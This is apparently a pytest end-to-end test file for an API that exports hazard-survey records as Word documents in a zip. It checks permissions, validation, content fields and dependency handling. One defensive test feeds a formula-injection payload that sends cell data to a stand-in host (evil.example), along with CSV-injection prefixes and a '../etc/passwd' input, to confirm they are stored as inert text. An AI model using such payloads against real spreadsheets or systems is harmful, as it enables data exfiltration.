# -*- coding: utf-8 -*-
"""
12_tests/e2e/test_records_export_docx.py - 记录批量导出 Word 判读快报（zip）

契约（A↔B 逐字）：POST /api/v2/projects/{pid}/records/export-docx
  请求体 JSON {"task_ids": [...]}（1~500 项；实库主键为 TEXT，形如 ts_6bd10f1e0add）
  响应 application/zip，文件名 records_docx_<YYYYmmdd_HHMMSS>.zip，
  zip 内每条记录一个 docx_<taskId>.docx；
  错误语义与 xlsx 导出同源：400 参数 / 403 权限（archived 写侧）/ 404 记录不存在或
  跨项目 / 503 依赖缺失（python-docx）。

本文件覆盖（工单 G3 ⑤）：
1. 鉴权后单条导出 → 200 zip 内恰 1 个 docx；多条 → 恰 N 个，文件名 docx_<taskId>.docx
2. 跨项目 task_id → 404（不区分成因，防探测）；不存在 task_id → 404
3. 未选（[] / 缺键 / 非 list）与超限（>500）→ 400；重复 id 去重保序
4. 权限：非成员 404；archived 可导出（read 口径）；未认证 401
5. 内容：docx 文本含记录真实取值（等级/灾种/时间/点位/描述/措施/造价），缺值为「—」；
   与 xlsx 取值逐字同源（同一 _export_cells）
6. 合规：法定等级恒 not_determinable_from_image；控制字符（\\x0b / \\x00）不致 500
7. 公式注入防护：'=...' 开头的用户串原样落文本、不进域（无 fldSimple/instrText）
8. 依赖：requirements.txt 声明 python-docx>=1.1；monkeypatch 导入失败 → 503
9. 部署脚本：python-docx pip 幂等行与 openpyxl 行并存（既有行不得删改）

零出网：TestClient + 隔离 users 库（conftest users_db autouse），任务 JSON 由
conftest _clean_runtime_products 逐测清理；所有 /api/v2 调用带 Bearer 头。
"""
from __future__ import annotations

import io
import html
import re
import sys
import uuid
import zipfile
from pathlib import Path
from types import SimpleNamespace

from fastapi.testclient import TestClient

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from importlib import util as _u
_app_spec = _u.spec_from_file_location("appmod_g3docx", str(ROOT / "13_backend" / "app.py"))
_app_mod = _u.module_from_spec(_app_spec)
sys.modules["appmod_g3docx"] = _app_mod
_app_spec.loader.exec_module(_app_mod)

_DASH = "—"
_STATUTORY = "not_determinable_from_image"


# ====== 夹具（与 test_records_filter_export.py 同口径：先读再写） ======

def _mk_user(prefix: str):
    am = _app_mod.authm
    name = prefix + uuid.uuid4().hex[:8]
    ok, msg = am.register(name, "G3-docx-pass#2026")
    assert ok, msg
    uid = next(u["id"] for u in am.list_users(search=name) if u["username"] == name)
    assert am.approve_user(uid, 0)
    token = am.make_token(uid, am.normalize_role("user"), name)
    return SimpleNamespace(id=uid, username=name, token=token,
                           headers={"Authorization": "Bearer " + token})


def _mk_project(client, headers, name=None) -> int:
    r = client.post("/api/v2/projects",
                    json={"name": name or ("g3docx项目" + uuid.uuid4().hex[:8])},
                    headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["project"]["id"]


def _mk_point(client, headers, pid, lat=30.1234567, lng=103.7654321, note=None) -> dict:
    body = {"lat": lat, "lng": lng}
    if note is not None:
        body["note_name"] = note
    r = client.post(f"/api/v2/projects/{pid}/points", json=body, headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["point"]


def _mk_task(client, headers, pid, point_id, tags=None) -> str:
    body = {"image_hashes": ["g3docx" + uuid.uuid4().hex[:12] + "0" * 45],
            "project_id": pid, "point_id": point_id}
    if tags:
        body["tags"] = tags
    r = client.post("/api/v2/analysis-tasks", json=body, headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["task_id"]


def _export(client, headers, pid, ids):
    return client.post(f"/api/v2/projects/{pid}/records/export-docx",
                       json={"task_ids": ids}, headers=headers)


def _zip_names(content: bytes):
    with zipfile.ZipFile(io.BytesIO(content)) as zf:
        assert zf.testzip() is None, "zip CRC 校验失败"
        return zf.namelist()


def _inner_docx(content: bytes, name: str) -> bytes:
    """从导出 zip 里取单个 docx 的字节（外层 zip → 内层 docx）。"""
    with zipfile.ZipFile(io.BytesIO(content)) as zf:
        return zf.read(name)


def _docx_text(content: bytes, name: str) -> str:
    """取 docx 正文纯文本（段落 + 表格单元格，按 XML 文本节点顺序拼接）。
    不依赖 python-docx 回读：直接读 word/document.xml（剥标签 + 反转义实体，
    与 Word 回读文本等价），顺带可断言有无域节点。"""
    with zipfile.ZipFile(io.BytesIO(_inner_docx(content, name))) as zf:
        xml = zf.read("word/document.xml").decode("utf-8")
    return html.unescape(re.sub(r"<[^>]+>", "", xml))


def _docx_xml(content: bytes, name: str) -> str:
    with zipfile.ZipFile(io.BytesIO(_inner_docx(content, name))) as zf:
        return zf.read("word/document.xml").decode("utf-8")


# ====== 1：单条 / 多条 → zip 内文件数 ======

def test_single_and_multi_export_zip_members(auth_headers):
    """鉴权后单条导出：zip 内恰 1 个 docx_<taskId>.docx；多条恰 N 个；
    响应 application/zip + 契约文件名 records_docx_<YYYYmmdd_HHMMSS>.zip +
    Content-Length；zip 内文件名逐字 = docx_<taskId>.docx。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    point = _mk_point(client, auth_headers, pid)
    tids = [_mk_task(client, auth_headers, pid, point["id"]) for _ in range(3)]

    r1 = _export(client, auth_headers, pid, [tids[0]])
    assert r1.status_code == 200, r1.text
    assert r1.headers["content-type"].startswith("application/zip"), r1.headers
    cd = r1.headers.get("content-disposition", "")
    m = re.search(r'filename="(records_docx_\d{8}_\d{6}\.zip)"', cd)
    assert m, cd
    assert "filename*=UTF-8''" in cd, cd
    assert r1.headers.get("content-length") == str(len(r1.content))
    assert _zip_names(r1.content) == [f"docx_{tids[0]}.docx"]

    r3 = _export(client, auth_headers, pid, tids)
    assert r3.status_code == 200, r3.text
    names = _zip_names(r3.content)
    assert len(names) == 3, names
    assert set(names) == {f"docx_{t}.docx" for t in tids}, names
    assert all(n.startswith("docx_ts_") and n.endswith(".docx") for n in names), names

    # 单条 zip 内文件是合法 docx（OOXML 必备成员齐全）
    with zipfile.ZipFile(io.BytesIO(r1.content)) as zf:
        inner = zipfile.ZipFile(io.BytesIO(zf.read(f"docx_{tids[0]}.docx")))
        members = inner.namelist()
    for need in ("[Content_Types].xml", "word/document.xml"):
        assert need in members, (need, members)


# ====== 2/3：跨项目 / 不存在 / 未选 / 超限 ======

def test_cross_project_and_missing_ids_are_404(auth_headers, users_db):
    """跨项目 task_id → 404（不区分成因，防跨项目探测）；不存在的 task_id → 404；
    混合（本项目 1 条 + 跨项目 1 条）→ 404（整体失败，不静默少出文件）；
    无点位记录（point_id NULL）→ 404（与 xlsx 导出同一取数范围）。"""
    import sqlite3
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    point = _mk_point(client, auth_headers, pid)
    mine = _mk_task(client, auth_headers, pid, point["id"])
    pid_b = _mk_project(client, auth_headers)
    point_b = _mk_point(client, auth_headers, pid_b)
    other = _mk_task(client, auth_headers, pid_b, point_b["id"])
    # 直插一条无点位记录（模拟存量/个人空间记录）：不进导出范围
    nopoint = "ts_g3np" + uuid.uuid4().hex[:6]
    conn = sqlite3.connect(str(users_db))
    try:
        conn.execute("INSERT INTO project_tasks(task_id, project_id, owner_uid, status,"
                     " created_at, point_id, image_count) VALUES(?,?,?, 'QUEUED', ?, NULL, 0)",
                     (nopoint, pid, 0, "2026-09-01T10:00:00+0800"))
        conn.commit()
    finally:
        conn.close()

    def _post(ids):
        return client.post(f"/api/v2/projects/{pid}/records/export-docx",
                           json={"task_ids": ids}, headers=auth_headers)

    assert _post([other]).status_code == 404
    assert _post(["ts_ffffffffffff"]).status_code == 404
    assert _post([mine, other]).status_code == 404
    assert _post([nopoint]).status_code == 404, "无点位记录不得进导出（同 xlsx 口径）"
    # 同一 task_id 在它自己的项目里可导出（证明上面 404 是项目口径而非 id 无效）
    r = client.post(f"/api/v2/projects/{pid_b}/records/export-docx",
                    json={"task_ids": [other]}, headers=auth_headers)
    assert r.status_code == 200, r.text


def test_empty_and_over_limit_task_ids_are_400(auth_headers):
    """未选（[]、缺键、null、非 list）与超限（>500 项）→ 400；元素非法 → 400；
    重复 id 去重后只出一个文件（不因重复膨胀）。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    point = _mk_point(client, auth_headers, pid)
    tid = _mk_task(client, auth_headers, pid, point["id"])
    url = f"/api/v2/projects/{pid}/records/export-docx"

    for body in ({"task_ids": []}, {}, {"task_ids": None}, {"task_ids": "ts_x"}):
        r = client.post(url, json=body, headers=auth_headers)
        assert r.status_code == 400, (body, r.status_code, r.text)
    # 501 项（≥1 ≤500 契约之外）：用真实 id 重复填充，命中上限判定
    over = [tid] * 501
    r = client.post(url, json={"task_ids": over}, headers=auth_headers)
    assert r.status_code == 400, r.text
    assert "500" in r.text, r.text
    # 恰好 500 项（同 id 重复）→ 200：上限按**传入项数**判定（契约「1~500 项」），
    # 去重后仍只出 1 个文件（重复不得膨胀 zip 或重复计数）
    r = client.post(url, json={"task_ids": [tid] * 500}, headers=auth_headers)
    assert r.status_code == 200, r.text
    assert _zip_names(r.content) == [f"docx_{tid}.docx"]
    # 元素非法形态 → 400
    for bad in ([1.5], [None], [""], ["../etc/passwd"], ["a" * 65], [True]):
        r = client.post(url, json={"task_ids": bad}, headers=auth_headers)
        assert r.status_code == 400, (bad, r.status_code, r.text)


# ====== 4：权限 ======

def test_permissions_member_outsider_archived_unauth(auth_headers, users_db):
    """成员 200；非成员 404；archived 项目可导出（read 口径）；未认证 401。"""
    import sqlite3
    member = _mk_user("g3dx_")
    outsider = _mk_user("g3dxo_")
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    conn = sqlite3.connect(str(users_db))
    try:
        conn.execute("INSERT INTO project_members(project_id, user_id, role, status,"
                     " joined_at) VALUES(?,?, 'member', 'active', datetime('now'))",
                     (pid, member.id))
        conn.commit()
    finally:
        conn.close()
    point = _mk_point(client, auth_headers, pid)
    tid = _mk_task(client, auth_headers, pid, point["id"])
    url = f"/api/v2/projects/{pid}/records/export-docx"

    assert client.post(url, json={"task_ids": [tid]},
                       headers=member.headers).status_code == 200
    assert client.post(url, json={"task_ids": [tid]},
                       headers=outsider.headers).status_code == 404
    assert client.post(url, json={"task_ids": [tid]}).status_code == 401
    assert client.post(url, json={"task_ids": [tid]},
                       headers={"Authorization": "Bearer bogus"}).status_code == 401
    # archived：read 放行
    assert client.patch(f"/api/v2/projects/{pid}", json={"status": "archived"},
                        headers=auth_headers).status_code == 200
    assert client.post(url, json={"task_ids": [tid]},
                       headers=member.headers).status_code == 200
    assert client.patch(f"/api/v2/projects/{pid}", json={"status": "active"},
                        headers=auth_headers).status_code == 200
    # 软删 → 404（owner 亦不可见）
    assert client.delete(f"/api/v2/projects/{pid}",
                         headers=auth_headers).status_code == 200
    assert client.post(url, json={"task_ids": [tid]},
                       headers=auth_headers).status_code == 404
    _app_mod.authm.delete_user(member.id)
    _app_mod.authm.delete_user(outsider.id)


# ====== 5/6/7：内容、合规、控制字符、公式注入 ======

def test_docx_content_fields_and_compliance(auth_headers):
    """docx 快报字段取自记录真实值（等级/灾种/时间/点位/位置/描述/措施/造价），
    缺值为「—」；经纬度与 xlsx 同为 '经度,纬度' 6 位小数；判别人真实；
    合规声明含法定等级锁定词；超长文本与换行不破坏 docx。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers, name="马边地质灾害调查")
    pt_a = _mk_point(client, auth_headers, pid, note="坡脚")
    pt_b = _mk_point(client, auth_headers, pid, lat=30.2, lng=103.2)
    t_full = _mk_task(client, auth_headers, pid, pt_a["id"], tags=["坡脚", "危岩"])
    t_empty = _mk_task(client, auth_headers, pid, pt_b["id"])
    r = client.patch(f"/api/v2/analysis-tasks/{t_full}/record",
                     json={"urgency": "E3", "hazard": "危岩",
                           "description": "坡脚岩体破碎，节理发育。",
                           "cause_summary": "节理发育",
                           "plan_summary": "设置警戒，禁止人员进入危险区，委托专业单位核查。",
                           "cost_digest": "5~8万"}, headers=auth_headers)
    assert r.status_code == 200, r.text

    r = _export(client, auth_headers, pid, [t_full, t_empty])
    assert r.status_code == 200, r.text
    names = _zip_names(r.content)
    assert len(names) == 2, names

    text_full = _docx_text(r.content, f"docx_{t_full}.docx")
    for expect in ("E3", "危岩", "坡脚", pt_a["code"], "正常",
                   "103.765432,30.123457", "坡脚岩体破碎，节理发育。",
                   "设置警戒，禁止人员进入危险区，委托专业单位核查。", "5~8万",
                   "坡脚、危岩", t_full):
        assert expect in text_full, (expect, text_full[:600])
    assert _STATUTORY in text_full, "合规声明须含法定等级锁定词"
    assert "不构成法定灾害等级认定" in text_full, text_full[:800]
    # 判别时间归一（与 xlsx 同口径 '%Y-%m-%d %H:%M:%S'）
    assert re.search(r"\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2}", text_full), text_full[:400]

    # 未填值记录：等级/灾种/描述/措施/造价一律「—」（不猜值）
    text_empty = _docx_text(r.content, f"docx_{t_empty}.docx")
    assert _DASH in text_empty
    for banned in ("E0", "E1", "E2", "E4"):
        assert banned not in text_empty, (banned, text_empty[:600])

    # 与 xlsx 取值逐字同源：同记录的 xlsx 行 == docx 文本包含的同一串
    xr = client.get(f"/api/v2/projects/{pid}/records/export.xlsx", headers=auth_headers)
    assert xr.status_code == 200, xr.text
    import openpyxl
    ws = openpyxl.load_workbook(io.BytesIO(xr.content)).active
    row = next(rr for rr in ws.iter_rows(min_row=2, values_only=True)
               if rr[0] == pt_a["code"])
    for cell in (row[2], row[3], row[5], row[7], row[8]):
        assert str(cell) in text_full, (cell, text_full[:600])


def test_control_chars_do_not_500_and_formula_text_is_inert(auth_headers):
    """控制字符（\\x0b 竖向制表 / \\x00 NUL）出现在用户可控串 → 仍 200（清洗后
    写入），不得落全局 handler 成 500；'=' 开头的串原样作文本落 w:t，不进域
    （document.xml 无 fldSimple/instrText）——与 xlsx data_type='s' 同精神。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    poison_name = "坡脚\x0b第二段"
    point = _mk_point(client, auth_headers, pid, note=poison_name)
    tid = _mk_task(client, auth_headers, pid, point["id"],
                   tags=["=1+1", '+1+1', "-1+1", "@SUM(A1)"])
    r = client.patch(f"/api/v2/analysis-tasks/{tid}/record",
                     json={"description": '=WEBSERVICE("http://evil.example/?d="&A1)',
                           "cause_summary": "NUL\x00char",
                           "cost_digest": "@cmd"},
                     headers=auth_headers)
    assert r.status_code == 200, r.text
    resp = _export(client, auth_headers, pid, [tid])
    assert resp.status_code == 200, (resp.status_code, resp.text[:400])
    xml = _docx_xml(resp.content, f"docx_{tid}.docx")
    assert "<w:fldSimple" not in xml and "<w:instrText" not in xml, "不得写域（公式注入面）"
    assert "=WEBSERVICE" in xml, "原文应保留为纯文本"
    text = _docx_text(resp.content, f"docx_{tid}.docx")
    assert '=WEBSERVICE("http://evil.example/?d="&A1)' in text, text[:600]
    assert "坡脚" in text and "第二段" in text, "控制字符清洗不得丢正文"
    assert "\x00" not in text and "\x0b" not in text, "非法控制字符不得进 XML"


# ====== 8/9：依赖声明与部署脚本（静态 + 503） ======

def test_python_docx_declared_and_503_on_missing(auth_headers, monkeypatch):
    """requirements.txt 声明 python-docx>=1.1；monkeypatch 使导入失败 →
    端点 503 'export dependency missing'（不得 500、不得 200 空 zip）；
    既有 openpyxl 行逐字未动（契约测试断言面）。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    point = _mk_point(client, auth_headers, pid)
    tid = _mk_task(client, auth_headers, pid, point["id"])
    req = (ROOT / "requirements.txt").read_text(encoding="utf-8")
    assert any(line.strip().startswith("python-docx") for line in req.splitlines()), req
    assert "python-docx>=1.1" in req, req
    assert ("openpyxl>=3.1             # W3：记录筛选导出 xlsx"
            "（/api/v2/projects/{pid}/records/export.xlsx）") in req, "既有 openpyxl 行不得删改"

    url = f"/api/v2/projects/{pid}/records/export-docx"
    assert client.post(url, json={"task_ids": [tid]},
                       headers=auth_headers).status_code == 200
    monkeypatch.setitem(sys.modules, "docx", None)   # 模拟未安装
    r = client.post(url, json={"task_ids": [tid]}, headers=auth_headers)
    assert r.status_code == 503, (r.status_code, r.text)
    assert "dependency" in r.text, r.text


def test_deploy_script_installs_python_docx_after_openpyxl():
    """部署脚本逐条 pip（不跑 -r requirements.txt）：python-docx 幂等安装行必须
    与既有 openpyxl 行并存，且顺序在其后；自检 need() 断言含新端点。"""
    script = (ROOT / "16_scripts" / "deploy_update_101.sh").read_text(encoding="utf-8")
    openpyxl_line = "\"$APP/.venv/bin/pip\" install -q 'openpyxl>=3.1'"
    docx_line = "\"$APP/.venv/bin/pip\" install -q 'python-docx>=1.1'"
    assert openpyxl_line in script, "既有 openpyxl 安装行不得删改"
    assert docx_line in script, "缺 python-docx 幂等安装行"
    assert script.index(openpyxl_line) < script.index(docx_line), "python-docx 行应在 openpyxl 行后"
    assert 'need("/api/v2/projects/{pid}/records/export-docx", "post")' in script
